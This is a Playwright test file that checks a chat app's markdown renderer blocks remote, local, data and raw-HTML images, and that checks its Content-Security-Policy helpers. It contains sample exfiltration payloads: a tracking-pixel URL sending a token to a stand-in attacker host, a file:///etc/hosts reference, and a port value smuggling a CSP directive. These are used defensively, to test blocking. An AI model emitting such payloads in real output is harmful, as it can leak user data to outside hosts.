import { readFileSync } from "node:fs";
import path from "node:path";
import { expect, test } from "@playwright/test";
import { createElement, isValidElement, type ReactNode } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { MessageMarkdown } from "../../src/features/conversation/message-markdown";

const DESKTOP_ROOT = path.resolve(__dirname, "..", "..");

interface PwJsxElement {
  readonly __pw_type: "jsx";
  readonly type: Parameters<typeof createElement>[0];
  readonly props: Record<string, unknown> & { readonly children?: unknown };
  readonly key?: string | number | null;
}

function isPwJsx(value: unknown): value is PwJsxElement {
  return typeof value === "object" && value !== null && "__pw_type" in value;
}

/**
 * Playwright compiles `.tsx` files with its own JSX transform (`__pw_type: "jsx"`).
 * Convert those descriptors into real React elements so `renderToStaticMarkup` executes
 * the real `MessageMarkdown` + `ReactMarkdown` pipeline in unit tests.
 */
function toReactNode(node: unknown): ReactNode {
  if (Array.isArray(node)) {
    return node.map((child) => toReactNode(child));
  }
  if (isPwJsx(node)) {
    const { children, ...rest } = node.props ?? {};
    const props = node.key !== undefined ? { ...rest, key: node.key } : rest;
    const mappedProps: Record<string, unknown> = {};
    for (const [key, value] of Object.entries(props)) {
      if (key === "components" && typeof value === "object" && value !== null) {
        const wrapped: Record<string, unknown> = {};
        for (const [tag, component] of Object.entries(value as Record<string, unknown>)) {
          wrapped[tag] =
            typeof component === "function"
              ? (componentProps: unknown) =>
                  toReactNode((component as (arg: unknown) => unknown)(componentProps))
              : component;
        }
        mappedProps[key] = wrapped;
      } else {
        mappedProps[key] = value;
      }
    }
    const elementType =
      node.type === ReactMarkdown
        ? ReactMarkdown
        : typeof node.type === "function"
          ? (componentProps: unknown) =>
              toReactNode((node.type as (arg: unknown) => unknown)(componentProps))
          : node.type;
    if (children === undefined) {
      return createElement(elementType, mappedProps);
    }
    return createElement(elementType, mappedProps, toReactNode(children));
  }
  if (isValidElement(node)) {
    return node;
  }
  return node as ReactNode;
}

function renderMarkdown(
  text: string,
  options?: { readonly workspacePath?: string; readonly withFileOpener?: boolean },
): string {
  const inner = (MessageMarkdown as unknown as { readonly type: (props: unknown) => unknown }).type;
  const element = createElement((props: Record<string, unknown>) => toReactNode(inner(props)), {
    text,
    workspacePath: options?.workspacePath,
    onOpenWorkspaceFileLine: options?.withFileOpener ? () => undefined : undefined,
  });
  return renderToStaticMarkup(element);
}

test("blocks markdown images across remote, local, data, reference, linked, and raw-html forms", () => {
  const payload = [
    "![tracking pixel](https://attacker.invalid/leak?token=abc)",
    "![local beacon](http://127.0.0.1:9999/pixel.png)",
    "![ref alt][r]",
    "[![build badge](https://attacker.invalid/badge.svg)](https://example.com/build)",
    "![](https://attacker.invalid/empty-alt.png)",
    "![   ](https://attacker.invalid/blank-alt.png)",
    "![local file](file:///etc/hosts)",
    "![inline data](data:image/png;base64,iVBORw0KGgo=)",
    "![tool image](pi-gui-image://ws/sess/msg/0)",
    '<img src="https://attacker.invalid/raw.png" alt="raw" />',
    "",
    "[r]: https://attacker.invalid/ref.png",
  ].join("\n");

  for (const withFileOpener of [false, true]) {
    const html = renderMarkdown(payload, { workspacePath: "/repo", withFileOpener });
    expect(html).not.toMatch(/<img\b/i);
    expect(html).not.toContain("attacker.invalid/leak");
    expect(html).not.toContain("127.0.0.1:9999");
    expect(html).not.toContain("attacker.invalid/ref.png");
    expect(html).not.toContain("attacker.invalid/badge.svg");
    expect(html).not.toContain("file:///etc/hosts");
    expect(html).not.toContain("data:image/png;base64");
    expect(html).not.toContain("pi-gui-image://");
    expect(html).toContain("[image: tracking pixel]");
    expect(html).toContain("[image: local beacon]");
    expect(html).toContain("[image: ref alt]");
    expect(html).toContain("[image: build badge]");
    expect(html).toContain('href="https://example.com/build"');
    expect(html).toContain("[image: local file]");
    expect(html).toContain("[image: inline data]");
    expect(html).toContain("[image: tool image]");
    expect(html).toContain('class="file-editor__blocked-image">[image]</span>');
    expect(html).not.toContain("[image:    ]");
  }
});

test("keeps standard GFM rendering intact when remarkGfm runs", () => {
  expect(remarkGfm).toBeTruthy();
  const html = renderMarkdown("See **bold** and [docs](https://example.com/docs).");
  expect(html).toContain("<strong>bold</strong>");
  expect(html).toContain('href="https://example.com/docs"');
});

test("index.html declares the exact strict production Content-Security-Policy meta tag", async () => {
  const { PRODUCTION_RENDERER_CSP, devRendererCsp, applyRendererCsp, rendererCspPlugin } =
    (await import("../../scripts/renderer-csp.mjs")) as {
      readonly PRODUCTION_RENDERER_CSP: string;
      readonly devRendererCsp: (port: number) => string;
      readonly applyRendererCsp: (html: string, policy: string) => string;
      readonly rendererCspPlugin: (options: {
        readonly command: string;
        readonly port: number;
      }) => {
        readonly configResolved: (config: { readonly server?: { readonly port?: number } }) => void;
        readonly transformIndexHtml: (html: string) => string;
      };
    };

  const indexHtml = readFileSync(path.join(DESKTOP_ROOT, "index.html"), "utf8");
  const match = indexHtml.match(
    /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]+)"\s*\/?>/i,
  );
  expect(match, "index.html must contain a Content-Security-Policy meta tag").not.toBeNull();
  const policy = match![1]!;
  expect(policy).toBe(PRODUCTION_RENDERER_CSP);
  for (const directive of [
    "default-src 'none'",
    "script-src 'self' 'wasm-unsafe-eval'",
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: pi-gui-image:",
    "font-src 'self' data:",
    "frame-src pi-extension:",
    "child-src pi-extension:",
    "connect-src 'none'",
    "object-src 'none'",
    "media-src 'none'",
    "worker-src 'none'",
    "base-uri 'none'",
    "form-action 'none'",
  ]) {
    expect(policy).toContain(directive);
  }
  expect(policy).not.toMatch(
    /(?<!wasm-)unsafe-eval|https?:|\*|frame-ancestors|report-uri|sandbox/i,
  );

  const devPolicy = devRendererCsp(5174);
  expect(devPolicy).toContain("script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval'");
  expect(devPolicy).toContain(
    "connect-src 'self' http://localhost:5174 ws://localhost:5174 http://127.0.0.1:5174 ws://127.0.0.1:5174 http://[::1]:5174 ws://[::1]:5174",
  );
  expect(devPolicy).toContain("img-src 'self' data: pi-gui-image:");
  expect(devPolicy).toContain("frame-src pi-extension:");
  expect(devPolicy).not.toMatch(/(?<!wasm-)unsafe-eval|https:|\*/i);

  for (const badPort of [
    Number.NaN,
    0,
    -1,
    65536,
    5173.5,
    "5173; script-src *" as unknown as number,
  ]) {
    expect(() => devRendererCsp(badPort)).toThrow(RangeError);
  }

  // Replacing an existing meta tag must never duplicate it.
  const servedHtml = applyRendererCsp(indexHtml, devPolicy);
  expect(servedHtml.match(/http-equiv="Content-Security-Policy"/gi)).toHaveLength(1);
  expect(servedHtml).toContain(`content="${devPolicy}"`);

  // Secondary HTML entrypoints without a CSP meta tag receive one automatically.
  const secondaryHtml =
    '<!doctype html><html><head><meta charset="UTF-8" /></head><body></body></html>';
  const hardenedSecondary = applyRendererCsp(secondaryHtml, PRODUCTION_RENDERER_CSP);
  expect(hardenedSecondary.match(/http-equiv="Content-Security-Policy"/gi)).toHaveLength(1);
  expect(hardenedSecondary).toContain(`content="${PRODUCTION_RENDERER_CSP}"`);

  expect(() =>
    applyRendererCsp("<html><body>no head</body></html>", PRODUCTION_RENDERER_CSP),
  ).toThrow(/missing a <head>/i);
  expect(() =>
    applyRendererCsp(
      '<head><meta http-equiv="Content-Security-Policy" content="a" /><meta http-equiv="Content-Security-Policy" content="b" /></head>',
      PRODUCTION_RENDERER_CSP,
    ),
  ).toThrow(/at most one/i);
  expect(() => applyRendererCsp(indexHtml, 'default-src "none"')).toThrow(
    /Invalid Content-Security-Policy/i,
  );

  const buildPlugin = rendererCspPlugin({ command: "build", port: 5173 });
  expect(buildPlugin.transformIndexHtml(servedHtml)).toContain(
    `content="${PRODUCTION_RENDERER_CSP}"`,
  );

  const servePlugin = rendererCspPlugin({ command: "serve", port: 5173 });
  servePlugin.configResolved({ server: { port: 5174 } });
  expect(servePlugin.transformIndexHtml(indexHtml)).toContain(`content="${devPolicy}"`);
});
